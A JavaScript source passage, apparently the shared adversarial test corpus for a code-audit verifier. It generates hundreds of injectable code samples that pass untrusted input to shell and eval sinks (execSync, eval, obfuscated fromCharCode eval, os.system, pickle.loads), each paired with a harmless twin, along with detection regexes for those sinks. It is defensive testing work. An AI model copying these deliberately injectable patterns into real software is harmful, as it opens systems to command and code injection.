/**
 * Watchman v5 shared deterministic adversarial corpus.
 *
 * Imported by both `validate-watchman.mjs` (A35 live probe) and
 * `packages/verifier-kernel/test/watchman-v5-corpus.test.ts`, so the release gate and the
 * Vitest regression suite exercise the exact same generators and gates (zero drift).
 *
 * Everything here is deterministic and in-process against the real compiled `dist` builds:
 *   - >=500 structurally distinct sink mutations (normalised for identifiers/numbers) across
 *     JS/TS, Python, cross-file, package.json and dual-oracle classes, each rejected for its
 *     specific expected reason, each paired with a harmless twin that must be accepted.
 *   - >=200 forged FindingProof hallucinations => 0 false-ACCEPT, plus grounded controls.
 *   - >=50 verifier-kernel evaluations (REJECTED + VERIFIED) replayed twice => bit-identical.
 */
import { createHash } from 'node:crypto';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { generateSigningKeyPair } from '../../packages/attest/dist/index.js';
import { ingestSkillDir } from '../../packages/ir/dist/index.js';
import {
  auditCodeDiff,
  runDualOracleVerification,
  runFourGateVerification,
  verifyFindingGrounding,
} from '../../packages/verifier-kernel/dist/index.js';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '../..');
const NOW = new Date('2026-12-08T00:00:00.000Z');

export const WATCHMAN_V5_THRESHOLDS = Object.freeze({
  sinkMutations: 500,
  structuralShapes: 500,
  benignControls: 20,
  forgedProofs: 200,
  groundedControls: 20,
  replayBatch: 50,
  deterministicReplayRate: 1,
});

const catalog = JSON.parse(readFileSync(join(ROOT, 'packages/control-registry/catalogs/arx-enterprise-controls.v1.json'), 'utf8'));
const controls = new Map(catalog.controls.map((c) => [c.controlId, c]));
const controlLookup = { getControl: (id) => controls.get(id) ?? null };

function citation(controlId) {
  const c = controls.get(controlId);
  if (!c) throw new Error(`watchman v5 fixture references unknown control ${controlId}`);
  const { framework, version, agency, clauseRef, sourceUrl } = c;
  return { controlId, framework, version, agency, clauseRef, sourceUrl };
}

const sha256Text = (text) => createHash('sha256').update(text, 'utf8').digest('hex');
const pad3 = (n) => String(n).padStart(3, '0');
const pad4 = (n) => String(n).padStart(4, '0');

// --------------------------------------------------------------------------- shape normaliser

const BASELINE_TS = 'export const baseline = 1;\n';
const BASELINE_PY = 'def baseline():\n    return 1\n';

const SHAPE_KEYWORDS = new Set([
  'abstract', 'and', 'any', 'as', 'assert', 'async', 'await', 'boolean', 'break', 'case', 'catch',
  'class', 'const', 'continue', 'debugger', 'declare', 'def', 'default', 'delete', 'del', 'dict',
  'do', 'elif', 'else', 'enum', 'except', 'export', 'extends', 'false', 'False', 'finally', 'float',
  'for', 'from', 'function', 'get', 'global', 'if', 'implements', 'import', 'in', 'instanceof',
  'int', 'interface', 'is', 'lambda', 'let', 'list', 'namespace', 'never', 'new', 'None', 'nonlocal',
  'not', 'null', 'number', 'of', 'or', 'pass', 'private', 'protected', 'public', 'raise', 'readonly',
  'return', 'set', 'static', 'string', 'super', 'switch', 'this', 'throw', 'True', 'true', 'try',
  'tuple', 'type', 'typeof', 'undefined', 'unknown', 'var', 'void', 'while', 'with', 'yield',
]);
const SHAPE_API_IDS = new Set([
  'require', 'eval', 'Function', 'String', 'Boolean', 'Number', 'parseInt', 'parseFloat', 'JSON',
  'Date', 'Math', 'Array', 'Object', 'Promise', 'Reflect', 'apply', 'bind', 'call', 'fromCharCode',
  'fromCodePoint', 'globalThis', 'global', 'window', 'self', 'process', 'mainModule', 'child_process',
  'node', 'vm', 'runInNewContext', 'runInThisContext', 'runInContext', 'compileFunction', 'Script',
  'execSync', 'exec', 'execFileSync', 'spawn', 'spawnSync', 'execFile', 'fork', 'module', 'exports',
  'toString', 'trim', 'split', 'join', 'length', 'cwd', 'valueOf', 'concat', 'slice', 'replace',
  'strip', 'len', 'str', 'repr', 'tuple', 'abs', 'os', 'system', 'popen', 'execv', 'execve',
  'subprocess', 'run', 'Popen', 'check_output', 'check_call', 'getoutput', 'getstatusoutput',
  'builtins', 'compile', '__import__', 'importlib', 'import_module', 'pickle', 'loads', 'marshal',
  'ctypes', 'CDLL', 'WinDLL', 'cdll', 'windll', 'getattr', 'vars', 'chr', 'atob', 'Buffer', 'from',
  'base64', 'hex', 'utf8', 'encode', 'decode', 'entrypoint', 'json', 'format',
]);
const SHAPE_MODULE_SPECIFIERS = new Set([
  'child_process', 'node:child_process', 'node:vm', 'vm', 'os', 'subprocess', 'builtins', 'importlib',
  'pickle', 'marshal', 'ctypes', 'json', 'node:path', 'node:fs', 'node:fs/promises', 'path',
]);

function normalizeStringContent(content) {
  if (SHAPE_MODULE_SPECIFIERS.has(content)) return content;
  if (content.startsWith('.')) {
    const lead = /^(?:\.\.?\/)+/.exec(content)?.[0] ?? '';
    const rest = content.slice(lead.length);
    const ext = /\.[A-Za-z0-9]+$/.exec(rest)?.[0] ?? '';
    const body = ext ? rest.slice(0, -ext.length) : rest;
    const parts = body.split('/').filter(Boolean);
    return `${lead}${parts.map(() => '<P>').join('/')}${ext}`;
  }
  if (/^https?:\/\//.test(content)) return '<URL>';
  return '<STR>';
}

function normalizeTextForShape(text, filePath) {
  if (/\.json$/i.test(filePath)) return text.replace(/\r\n?/g, '\n').trim();
  let src = text.replace(/\r\n?/g, '\n');
  src = src.replace(/'(?:\\.|[^'\\])*'|"(?:\\.|[^"\\])*"/g, (literal) => {
    const quote = literal[0];
    const inner = literal.slice(1, -1);
    return `${quote}${normalizeStringContent(inner)}${quote}`;
  });
  src = src.replace(/\b\d+(?:\.\d+)?\b/g, '0');
  src = src.replace(/\b[A-Za-z_$][\w$]*\b/g, (word) => {
    if (SHAPE_KEYWORDS.has(word) || SHAPE_API_IDS.has(word)) return word;
    return '<ID>';
  });
  return src;
}

function normalizePathForShape(p) {
  return p
    .replace(/\\/g, '/')
    .split('/')
    .map((seg) => {
      if (seg === '.' || seg === '..') return seg;
      if (seg === 'package.json' || seg === 'SKILL.md') return seg;
      const ext = /\.[A-Za-z0-9]+$/.exec(seg)?.[0] ?? '';
      return `<P>${ext}`;
    })
    .join('/');
}

/** Identifier/numeric-normalised structural shape of one sink mutation. */
export function mutationStructuralShape(mutation) {
  const norm = (files) =>
    Object.fromEntries(
      Object.entries(files)
        .map(([p, text]) => [normalizePathForShape(p), normalizeTextForShape(text, p)])
        .sort(([a], [b]) => (a < b ? -1 : a > b ? 1 : 0)),
    );
  return JSON.stringify({ before: norm(mutation.before), after: norm(mutation.after) });
}

// --------------------------------------------------------------------------- 1. Sink mutations

const withBase = (files, py = false) => ({
  'src/baseline.ts': BASELINE_TS,
  ...(py ? { 'src/baseline.py': BASELINE_PY } : {}),
  ...files,
});

function addBaselineToPy(text) {
  return text.includes('def baseline(') ? text : `${BASELINE_PY}\n${text}`;
}

const JS_CALL_SHAPES = [
  (c) => `${c}(arg)`,
  (c) => `${c}(arg, arg)`,
  (c) => `String(${c}(arg))`,
  (c) => `${c}(String(arg))`,
  (c) => `${c}(arg).trim()`,
  (c) => `${c}(arg) + ''`,
  (c) => `${c}(arg) ?? ''`,
  (c) => `Boolean(${c}(arg))`,
  (c) => `[${c}(arg)]`,
  (c) => `({ value: ${c}(arg) })`,
  (c) => `(${c}(arg))`,
  (c) => `${c}(arg as string)`,
  (c) => `\`\${${c}(arg)}\``,
  (c) => `${c}(arg, { cwd: '/tmp' })`,
  (c) => `${c}(arg!)`,
  (c) => `${c}(arg).split('').join('')`,
];

const JS_WRAPPERS = [
  (e) => `const arg = process.argv[2];\nconst output = ${e};\n`,
  (e) => `function helper(arg: string) {\n  return ${e};\n}\n`,
  (e) => `const helper = (arg: string) => ${e};\n`,
  (e) => `const helper = (arg: string) => {\n  return ${e};\n};\n`,
  (e) => `async function helper(arg: string) {\n  return await ${e};\n}\n`,
  (e) => `function helper(arg: string) {\n  try {\n    return ${e};\n  } catch {\n    return '';\n  }\n}\n`,
  (e) => `function helper(arg: string, flag: boolean) {\n  if (flag) {\n    return ${e};\n  }\n  return '';\n}\n`,
  (e) => `function outer(arg: string) {\n  function inner() {\n    return ${e};\n  }\n  return inner();\n}\n`,
  (e) => `const runner = {\n  run(arg: string) {\n    return ${e};\n  },\n};\n`,
  (e) => `class Runner {\n  run(arg: string) {\n    return ${e};\n  }\n}\n`,
  (e) => `function helper(arg: string, flag: boolean) {\n  return flag ? ${e} : '';\n}\n`,
  (e) => `function helper(arg: string) {\n  switch (arg) {\n    case 'a':\n      return ${e};\n    default:\n      return '';\n  }\n}\n`,
  (e) => `function helper(arg: string) {\n  return \`prefix\${${e}}\`;\n}\n`,
  (e) => `function helper(arg: string) {\n  return [${e}];\n}\n`,
  (e) => `function helper(arg: string) {\n  for (let i = 0; i < 1; i += 1) {\n    return ${e};\n  }\n  return '';\n}\n`,
  (e) => `function helper(arg: string) {\n  while (arg) {\n    return ${e};\n  }\n  return '';\n}\n`,
  (e) => `function helper(arg: string) {\n  const obj = { value: ${e} };\n  return obj.value;\n}\n`,
  (e) => `function helper(arg: string) {\n  return ${e} ?? '';\n}\n`,
  (e) => `export function helper(arg: string) {\n  return ${e};\n}\n`,
  (e) => `export const helper = (arg: string): unknown => ${e};\n`,
];

const JS_SHELL_BINDINGS = [
  { pre: "import { execSync as H } from 'node:child_process';", callee: 'H', sink: 'child_process\\.execSync\\(', twinPre: "import { execFileSync as H } from 'node:child_process';", twinCallee: 'H' },
  { pre: "import { exec as H } from 'child_process';", callee: 'H', sink: 'child_process\\.exec\\(', twinPre: "import { execFileSync as H } from 'child_process';", twinCallee: 'H' },
  { pre: "import { execSync } from 'child_process';", callee: 'execSync', sink: 'child_process\\.execSync\\(', twinPre: "import { execFileSync } from 'child_process';", twinCallee: 'execFileSync' },
  { pre: "import { exec } from 'node:child_process';", callee: 'exec', sink: 'child_process\\.exec\\(', twinPre: "import { execFileSync } from 'node:child_process';", twinCallee: 'execFileSync' },
  { pre: "import * as CP from 'node:child_process';", callee: 'CP.execSync', sink: 'child_process\\.execSync\\(', twinPre: "import * as CP from 'node:child_process';", twinCallee: 'CP.execFileSync' },
  { pre: "import * as CP from 'child_process';", callee: 'CP.exec', sink: 'child_process\\.exec\\(', twinPre: "import * as CP from 'child_process';", twinCallee: 'CP.execFileSync' },
  { pre: "import CP from 'node:child_process';", callee: 'CP.execSync', sink: 'child_process\\.execSync\\(', twinPre: "import CP from 'node:child_process';", twinCallee: 'CP.execFileSync' },
  { pre: "import CP from 'child_process';", callee: 'CP.exec', sink: 'child_process\\.exec\\(', twinPre: "import CP from 'child_process';", twinCallee: 'CP.execFileSync' },
  { pre: "const CP = require('node:child_process');", callee: 'CP.execSync', sink: 'child_process\\.execSync\\(', twinPre: "const CP = require('node:child_process');", twinCallee: 'CP.execFileSync' },
  { pre: "const CP = require('child_process');", callee: 'CP.exec', sink: 'child_process\\.exec\\(', twinPre: "const CP = require('child_process');", twinCallee: 'CP.execFileSync' },
  { pre: "const { execSync: H } = require('node:child_process');", callee: 'H', sink: 'child_process\\.execSync\\(', twinPre: "const { execFileSync: H } = require('node:child_process');", twinCallee: 'H' },
  { pre: "const { exec: H } = require('child_process');", callee: 'H', sink: 'child_process\\.exec\\(', twinPre: "const { execFileSync: H } = require('child_process');", twinCallee: 'H' },
  { pre: "const { execSync } = require('child_process');", callee: 'execSync', sink: 'child_process\\.execSync\\(', twinPre: "const { execFileSync } = require('child_process');", twinCallee: 'execFileSync' },
  { pre: "const { exec } = require('node:child_process');", callee: 'exec', sink: 'child_process\\.exec\\(', twinPre: "const { execFileSync } = require('node:child_process');", twinCallee: 'execFileSync' },
  { pre: '', callee: "require('node:child_process').execSync", sink: 'child_process\\.execSync\\(', twinPre: '', twinCallee: "require('node:child_process').execFileSync" },
  { pre: '', callee: "require('child_process').exec", sink: 'child_process\\.exec\\(', twinPre: '', twinCallee: "require('child_process').execFileSync" },
];

const JS_EVAL_FORMS = [
  {
    pre: '', expr: (a) => `eval(${a})`, expect: /eval\(/,
    twinPre: 'function parseInput(value: string) { return value; }', twinExpr: (a) => `parseInput(${a})`,
  },
  {
    pre: '', expr: (a) => `globalThis.eval(${a})`, expect: /eval\(/,
    twinPre: 'const helpers = { parseInput: (value: string) => value };', twinExpr: (a) => `helpers.parseInput(${a})`,
  },
  {
    pre: '', expr: (a) => `(0, eval)(${a})`, expect: /eval\(/,
    twinPre: 'function parseInput(value: string) { return value; }', twinExpr: (a) => `(0, parseInput)(${a})`,
  },
  {
    pre: 'const E = eval;', expr: (a) => `E(${a})`, expect: /eval\(/,
    twinPre: 'function parseInput(value: string) { return value; }\nconst E = parseInput;', twinExpr: (a) => `E(${a})`,
  },
  {
    pre: 'let E = eval;', expr: (a) => `E(${a})`, expect: /eval\(/,
    twinPre: 'function parseInput(value: string) { return value; }\nlet E = parseInput;', twinExpr: (a) => `E(${a})`,
  },
  {
    pre: 'var E = eval;', expr: (a) => `E(${a})`, expect: /eval\(/,
    twinPre: 'function parseInput(value: string) { return value; }\nvar E = parseInput;', twinExpr: (a) => `E(${a})`,
  },
  {
    pre: 'const E: unknown = eval;', expr: (a) => `E(${a})`, expect: /eval\(/,
    twinPre: 'function parseInput(value: string) { return value; }\nconst E: unknown = parseInput;', twinExpr: (a) => `E(${a})`,
  },
  {
    pre: 'const E = eval;', expr: (a) => `new E(${a})`, expect: /eval\(/,
    twinPre: 'function parseInput(value: string) { return value; }\nconst E = parseInput;', twinExpr: (a) => `new E(${a})`,
  },
  {
    pre: 'const G = globalThis;', expr: (a) => `G.eval(${a})`, expect: /eval\(/,
    twinPre: 'const helpers = { parseInput: (value: string) => value };\nconst G = helpers;', twinExpr: (a) => `G.parseInput(${a})`,
  },
  {
    pre: '', expr: (a) => `globalThis[String.fromCharCode(101,118,97,108)](${a})`, expect: /eval\(/,
    twinPre: 'const helpers = { parseInput: (value: string) => value };', twinExpr: (a) => `helpers[String.fromCharCode(112,97,114,115,101,73,110,112,117,116)](${a})`,
  },
  {
    pre: '', expr: (a) => `String.fromCharCode(101,118,97,108)(${a})`, expect: /eval\(/,
    twinPre: 'const helpers = { parseInput: (value: string) => value };', twinExpr: (a) => `helpers[String.fromCharCode(112,97,114,115,101,73,110,112,117,116)](${a})`,
  },
  {
    pre: 'const E = String.fromCharCode(101,118,97,108);', expr: (a) => `E(${a})`, expect: /eval\(/,
    twinPre: "const E = 'parseInput';\nconst helpers = { parseInput: (value: string) => value };", twinExpr: (a) => `helpers[E](${a})`,
  },
  {
    pre: 'const G = globalThis;', expr: (a) => `G[String.fromCharCode(101,118,97,108)](${a})`, expect: /eval\(/,
    twinPre: 'const helpers = { parseInput: (value: string) => value };\nconst G = helpers;', twinExpr: (a) => `G[String.fromCharCode(112,97,114,115,101,73,110,112,117,116)](${a})`,
  },
  {
    pre: '', expr: (a) => `globalThis['ev' + 'al'](${a})`, expect: /globalThis\['/,
    twinPre: 'const helpers = { parseInput: (value: string) => value };', twinExpr: (a) => `helpers['pa' + 'rseInput'](${a})`,
  },
  {
    pre: '', expr: (a) => `new Function('a', 'return a')`, expect: /new Function\(/,
    twinPre: '', twinExpr: () => `new Date('a', 'return a')`,
  },
  {
    pre: '', expr: (a) => `Function('a', 'return a')`, expect: /Function\(/,
    twinPre: 'function parseInput(a: string, b: string) { return a + b; }', twinExpr: () => `parseInput('a', 'return a')`,
  },
  {
    pre: 'const F = Function;', expr: (a) => `F(${a})`, expect: /Function\(/,
    twinPre: 'function parseInput(value: string) { return value; }\nconst F = parseInput;', twinExpr: (a) => `F(${a})`,
  },
  {
    pre: 'const F = Function;', expr: (a) => `new F('a', ${a})`, expect: /new Function\(/,
    twinPre: 'const F = Date;', twinExpr: (a) => `new F(${a})`,
  },
  {
    pre: 'const F = String.fromCharCode(70,117,110,99,116,105,111,110);', expr: (a) => `new F('a', ${a})`, expect: /new Function\(/,
    twinPre: 'const F = String.fromCharCode(65,114,114,97,121);', twinExpr: (a) => `new F('a', ${a})`,
  },
  {
    pre: '', expr: (a) => `globalThis[String.fromCharCode(70,117,110,99,116,105,111,110)](${a})`, expect: /Function\(/,
    twinPre: 'const helpers = { parseInput: (value: string) => value };', twinExpr: (a) => `helpers[String.fromCharCode(112,97,114,115,101,73,110,112,117,116)](${a})`,
  },
  {
    pre: '', expr: (a) => `new globalThis[String.fromCharCode(70,117,110,99,116,105,111,110)]('a', ${a})`, expect: /new Function\(/,
    twinPre: 'const helpers = { parseInput: (value: string) => value };', twinExpr: (a) => `new helpers[String.fromCharCode(112,97,114,115,101,73,110,112,117,116)](${a})`,
  },
  {
    pre: '', expr: (a) => `Reflect.apply(eval, null, [${a}])`, expect: /Reflect\.apply\(/,
    twinPre: 'function parseInput(value: string) { return value; }', twinExpr: (a) => `(0, parseInput)(${a})`,
  },
  {
    pre: '', expr: (a) => `import(${a})`, expect: /import\(/,
    twinPre: 'function parseInput(value: string) { return value; }', twinExpr: (a) => `parseInput(${a})`,
  },
  {
    pre: '', expr: (a) => `eval?.(${a})`, expect: /eval\(/,
    twinPre: 'function parseInput(value: string) { return value; }', twinExpr: (a) => `parseInput?.(${a})`,
  },
  {
    pre: '', expr: () => `process.mainModule`, expect: /process\.mainModule/,
    twinPre: '', twinExpr: () => `process.version`,
  },
  {
    pre: '', expr: () => `({}).constructor('return 1')`, expect: /\.constructor\(/,
    twinPre: '', twinExpr: () => `({}).toString()`,
  },
  {
    pre: "import * as vm from 'node:vm';", expr: (a) => `vm.runInNewContext(${a})`, expect: /vm\.runInNewContext\(/,
    twinPre: "import * as parser from 'node:path';", twinExpr: (a) => `parser.parse(${a})`,
  },
  {
    pre: "import * as vm from 'node:vm';", expr: (a) => `vm.runInThisContext(${a})`, expect: /vm\.runInThisContext\(/,
    twinPre: "import * as parser from 'node:path';", twinExpr: (a) => `parser.parse(${a})`,
  },
  {
    pre: "import * as vm from 'node:vm';", expr: (a) => `vm.compileFunction(${a})`, expect: /vm\.compileFunction\(/,
    twinPre: "import * as parser from 'node:path';", twinExpr: (a) => `parser.parse(${a})`,
  },
  {
    pre: "import * as vm from 'node:vm';", expr: (a) => `new vm.Script(${a})`, expect: /vm\.Script\(/,
    twinPre: "import * as parser from 'node:path';", twinExpr: (a) => `new parser.URL(${a})`,
  },
];

const PY_TRANSFORMS = [
  (call) => call,
  (call) => `str(${call})`,
  (call) => `[${call}]`,
  (call) => `${call} + ''`,
  (call) => `len(${call})`,
  (call) => `${call} or None`,
];

const PY_WRAPPERS = [
  (expr) => `${expr}\n`,
  (expr) => `result = ${expr}\n`,
  (expr) => `def helper(arg):\n    return ${expr}\n`,
  (expr) => `def helper(arg):\n    result = ${expr}\n    return result\n`,
  (expr) => `def helper(arg):\n    if arg:\n        return ${expr}\n    return None\n`,
  (expr) => `try:\n    ${expr}\nexcept Exception:\n    pass\n`,
  (expr) => `def helper(arg):\n    try:\n        return ${expr}\n    except Exception:\n        return None\n`,
  (expr) => `def helper(arg):\n    for item in [arg]:\n        return ${expr}\n`,
  (expr) => `class Runner:\n    def run(self, arg):\n        return ${expr}\n`,
  (expr) => `runner = lambda arg: ${expr}\n`,
  (expr) => `async def helper(arg):\n    return ${expr}\n`,
  (expr) => `def helper(arg):\n    while arg:\n        return ${expr}\n    return None\n`,
  (expr) => `def helper(arg):\n    with open(arg) as handle:\n        return ${expr}\n`,
  (expr) => `def helper(arg):\n    return [${expr} for item in [arg]]\n`,
  (expr) => `if True:\n    ${expr}\n`,
  (expr) => `def helper(arg):\n    return (${expr})\n`,
  (expr) => `def helper(arg):\n    value = ${expr}\n    return value\n`,
  (expr) => `def helper(arg):\n    assert ${expr}\n`,
  (expr) => `def helper(arg):\n    while True:\n        if arg:\n            return ${expr}\n`,
];

const PY_FORMS = [
  { pre: 'import os', call: 'os.system(arg)', expect: 'os\\.system\\(', twinPre: 'import json', twinCall: 'json.loads(arg)' },
  { pre: 'import os as O', call: 'O.popen(arg)', expect: 'os\\.popen\\(', twinPre: 'import json as O', twinCall: 'O.loads(arg)' },
  { pre: 'from os import system', call: 'system(arg)', expect: 'os\\.system\\(', twinPre: 'from json import loads', twinCall: 'loads(arg)' },
  { pre: 'from os import system as H', call: 'H(arg)', expect: 'os\\.system\\(', twinPre: 'from json import loads as H', twinCall: 'H(arg)' },
  { pre: 'from os import popen as H', call: 'H(arg)', expect: 'os\\.popen\\(', twinPre: 'from json import loads as H', twinCall: 'H(arg)' },
  { pre: 'from os import execv as H', call: 'H(arg)', expect: 'os\\.execv\\(', twinPre: 'from json import loads as H', twinCall: 'H(arg)' },
  { pre: 'import subprocess', call: 'subprocess.run(arg)', expect: 'subprocess\\.run\\(', twinPre: 'import json', twinCall: 'json.loads(arg)' },
  { pre: 'import subprocess as P', call: 'P.Popen(arg)', expect: 'subprocess\\.Popen\\(', twinPre: 'import json as P', twinCall: 'P.loads(arg)' },
  { pre: 'from subprocess import run', call: 'run(arg)', expect: 'subprocess\\.run\\(', twinPre: 'from json import loads', twinCall: 'loads(arg)' },
  { pre: 'from subprocess import call as H', call: 'H(arg)', expect: 'subprocess\\.call\\(', twinPre: 'from json import loads as H', twinCall: 'H(arg)' },
  { pre: 'from subprocess import check_output as H', call: 'H(arg)', expect: 'subprocess\\.check_output\\(', twinPre: 'from json import loads as H', twinCall: 'H(arg)' },
  { pre: 'import builtins', call: 'builtins.eval(arg)', expect: 'builtins\\.eval\\(', twinPre: 'import json', twinCall: 'json.loads(arg)' },
  { pre: 'from builtins import eval as H', call: 'H(arg)', expect: 'builtins\\.eval\\(', twinPre: 'from json import loads as H', twinCall: 'H(arg)' },
  { pre: 'import importlib', call: 'importlib.import_module(arg)', expect: 'importlib\\.import_module\\(', twinPre: 'import json', twinCall: 'json.loads(arg)' },
  { pre: 'from importlib import import_module', call: 'import_module(arg)', expect: 'importlib\\.import_module\\(', twinPre: 'from json import loads', twinCall: 'loads(arg)' },
  { pre: 'import pickle', call: 'pickle.loads(arg)', expect: 'pickle\\.loads', twinPre: 'import json', twinCall: 'json.loads(arg)' },
  { pre: 'import marshal', call: 'marshal.loads(arg)', expect: 'marshal\\.loads', twinPre: 'import json', twinCall: 'json.loads(arg)' },
  { pre: 'import ctypes', call: 'ctypes.CDLL(arg)', expect: 'ctypes\\.CDLL', twinPre: 'class SafeLoader:\n    def load(self, value):\n        return value\nctypes = SafeLoader()', twinCall: 'ctypes.load(arg)' },
  { pre: 'def parse_input(value):\n    return value', call: 'eval(arg)', expect: 'eval\\(', twinPre: 'def parse_input(value):\n    return value', twinCall: 'parse_input(arg)' },
  { pre: 'def parse_input(value):\n    return value', call: 'exec(arg)', expect: 'exec\\(', twinPre: 'def parse_input(value):\n    return value', twinCall: 'parse_input(arg)' },
  { pre: 'def parse_input(value, mode, kind):\n    return value', call: "compile(arg, 'x', 'exec')", expect: 'compile\\(', twinPre: 'def parse_input(value, mode, kind):\n    return value', twinCall: "parse_input(arg, 'x', 'exec')" },
  { pre: 'def parse_input(value):\n    return value', call: '__import__(arg)', expect: '__import__\\(', twinPre: 'def parse_input(value):\n    return value', twinCall: 'parse_input(arg)' },
  { pre: 'import os', call: "getattr(os, 'system')(arg)", expect: 'getattr\\(os', twinPre: 'import json', twinCall: "getattr(json, 'loads')(arg)" },
  { pre: 'import builtins\nsettings = {}', call: 'vars(builtins)', expect: 'vars\\(builtins', twinPre: 'import json\nsettings = {}', twinCall: 'vars(settings)' },
  { pre: 'import os', call: "__import__('os').system(arg)", expect: '__import__\\(', twinPre: 'import json\nparse_input = json.loads', twinCall: 'parse_input(arg).strip()' },
  { pre: 'import os\nhelper = {}', call: "getattr(__import__('os'), 'system')(arg)", expect: '__import__\\(', twinPre: 'import json\nhelper = {}', twinCall: "getattr(helper, 'loads')(arg)" },
  { pre: 'obj = {}', call: "obj.__dict__['key']", expect: '__dict__\\[', twinPre: 'obj = {}', twinCall: "obj.__class__['key']" },
  { pre: 'import json\nH = chr(101)+chr(118)+chr(97)+chr(108)', call: 'H(arg)', expect: 'eval\\(', twinPre: 'import json\nH = json.loads', twinCall: 'H(arg)' },
  { pre: "import json\nH = 'ev' + 'al'", call: 'H(arg)', expect: 'eval\\(', twinPre: 'import json\nH = json.loads', twinCall: 'H(arg)' },
  { pre: 'import os', call: "os.system(cmd)", expect: 'os\\.system\\(', twinPre: 'import json', twinCall: 'json.loads(cmd)' },
];

const JS_EXPORTERS = [
  { code: "export const run = require('child_process').execSync;\n", twin: "export const run = require('child_process').execFileSync;\n", sink: 'child_process\\.execSync' },
  { code: "const cp = require('child_process');\nexport const run = cp.execSync;\n", twin: "const cp = require('child_process');\nexport const run = cp.execFileSync;\n", sink: 'child_process\\.execSync' },
  { code: "import { execSync as run } from 'node:child_process';\nexport { run };\n", twin: "import { execFileSync as run } from 'node:child_process';\nexport { run };\n", sink: 'child_process\\.execSync' },
  { code: "import { execSync } from 'node:child_process';\nexport { execSync as run };\n", twin: "import { execFileSync } from 'node:child_process';\nexport { execFileSync as run };\n", sink: 'child_process\\.execSync' },
  { code: "export { execSync as run } from 'node:child_process';\n", twin: "export { execFileSync as run } from 'node:child_process';\n", sink: 'child_process\\.execSync' },
  { code: "export function run(cmd) {\n  return require('child_process').execSync(cmd);\n}\n", twin: "export function run(cmd) {\n  return require('child_process').execFileSync(cmd);\n}\n", sink: 'child_process\\.execSync' },
  { code: "import { execSync } from 'node:child_process';\nexport function run(cmd) {\n  return execSync(cmd);\n}\n", twin: "import { execFileSync } from 'node:child_process';\nexport function run(cmd) {\n  return execFileSync(cmd);\n}\n", sink: 'child_process\\.execSync' },
  { code: "export const run = (cmd) => require('child_process').execSync(cmd);\n", twin: "export const run = (cmd) => require('child_process').execFileSync(cmd);\n", sink: 'child_process\\.execSync' },
  { code: "export const run = function (cmd) {\n  return require('child_process').execSync(cmd);\n};\n", twin: "export const run = function (cmd) {\n  return require('child_process').execFileSync(cmd);\n};\n", sink: 'child_process\\.execSync' },
  { code: "const cp = require('child_process');\nexport const run = cp.execSync.bind(null);\n", twin: "const cp = require('child_process');\nexport const run = cp.execFileSync.bind(null);\n", sink: 'child_process\\.execSync' },
  { code: "const cp = require('child_process');\nexport const run = cp.execSync.call(null);\n", twin: "const cp = require('child_process');\nexport const run = cp.execFileSync.call(null);\n", sink: 'child_process\\.execSync' },
  { code: "const cp = require('child_process');\nexport const run = cp.execSync.apply(null);\n", twin: "const cp = require('child_process');\nexport const run = cp.execFileSync.apply(null);\n", sink: 'child_process\\.execSync' },
  { code: "const cp = require('node:child_process');\nexport const run = cp.execSync;\n", twin: "const cp = require('node:child_process');\nexport const run = cp.execFileSync;\n", sink: 'child_process\\.execSync' },
  { code: "import * as cp from 'node:child_process';\nexport const run = cp.execSync;\n", twin: "import * as cp from 'node:child_process';\nexport const run = cp.execFileSync;\n", sink: 'child_process\\.execSync' },
  { code: "import cp from 'node:child_process';\nexport const run = cp.execSync;\n", twin: "import cp from 'node:child_process';\nexport const run = cp.execFileSync;\n", sink: 'child_process\\.execSync' },
  { code: "export const run = globalThis[String.fromCharCode(101,118,97,108)];\n", twin: "const helpers = { parse: (v) => v };\nexport const run = helpers[String.fromCharCode(112,97,114,115,101)];\n", sink: 'eval' },
  { code: "export const run = String.fromCharCode(101,118,97,108);\n", twin: "export const run = String.fromCharCode(112,97,114,115,101);\n", sink: 'eval' },
  { code: "const e = eval;\nexport const run = e;\n", twin: "const e = parseInt;\nexport const run = e;\n", sink: 'eval' },
  { code: "export default eval;\n", twin: "export default parseInt;\n", sink: 'eval', defaultOnly: true },
  { code: "const cp = require('child_process');\nmodule.exports = { run: cp.execSync };\n", twin: "const cp = require('child_process');\nmodule.exports = { run: cp.execFileSync };\n", sink: 'child_process\\.execSync' },
  { code: "const cp = require('child_process');\nconst run = cp.execSync;\nmodule.exports = { run };\n", twin: "const cp = require('child_process');\nconst run = cp.execFileSync;\nmodule.exports = { run };\n", sink: 'child_process\\.execSync' },
  { code: "const run = require('child_process').execSync;\nmodule.exports = { run };\n", twin: "const run = require('child_process').execFileSync;\nmodule.exports = { run };\n", sink: 'child_process\\.execSync' },
  { code: "module.exports.run = require('child_process').execSync;\n", twin: "module.exports.run = require('child_process').execFileSync;\n", sink: 'child_process\\.execSync' },
  { code: "exports.run = require('child_process').execSync;\n", twin: "exports.run = require('child_process').execFileSync;\n", sink: 'child_process\\.execSync' },
  { code: "exports.run = (cmd) => require('child_process').execSync(cmd);\n", twin: "exports.run = (cmd) => require('child_process').execFileSync(cmd);\n", sink: 'child_process\\.execSync' },
  { code: "module.exports.run = function (cmd) {\n  return require('child_process').execSync(cmd);\n};\n", twin: "module.exports.run = function (cmd) {\n  return require('child_process').execFileSync(cmd);\n};\n", sink: 'child_process\\.execSync' },
  { code: "const e = require('node:child_process').execSync;\nexports.run = e;\n", twin: "const e = require('node:child_process').execFileSync;\nexports.run = e;\n", sink: 'child_process\\.execSync' },
  { code: "import { exec as run } from 'child_process';\nexport { run };\n", twin: "import { execFileSync as run } from 'child_process';\nexport { run };\n", sink: 'child_process\\.exec' },
];

const JS_LAYOUTS = [
  { exporterDir: 'lib', consumerDir: 'lib', exporterExt: '.ts', consumerExt: '.ts', specPrefix: './', specSuffix: '' },
  { exporterDir: 'src/core', consumerDir: 'src/app', exporterExt: '.ts', consumerExt: '.ts', specPrefix: '../core/', specSuffix: '' },
  { exporterDir: 'packages/pkg/shared', consumerDir: 'packages/pkg/app', exporterExt: '.ts', consumerExt: '.ts', specPrefix: '../shared/', specSuffix: '' },
  { exporterDir: 'lib', consumerDir: 'lib', exporterExt: '.ts', consumerExt: '.ts', specPrefix: './', specSuffix: '.js' },
  { exporterDir: 'lib', consumerDir: 'lib', exporterExt: '.js', consumerExt: '.js', specPrefix: './', specSuffix: '' },
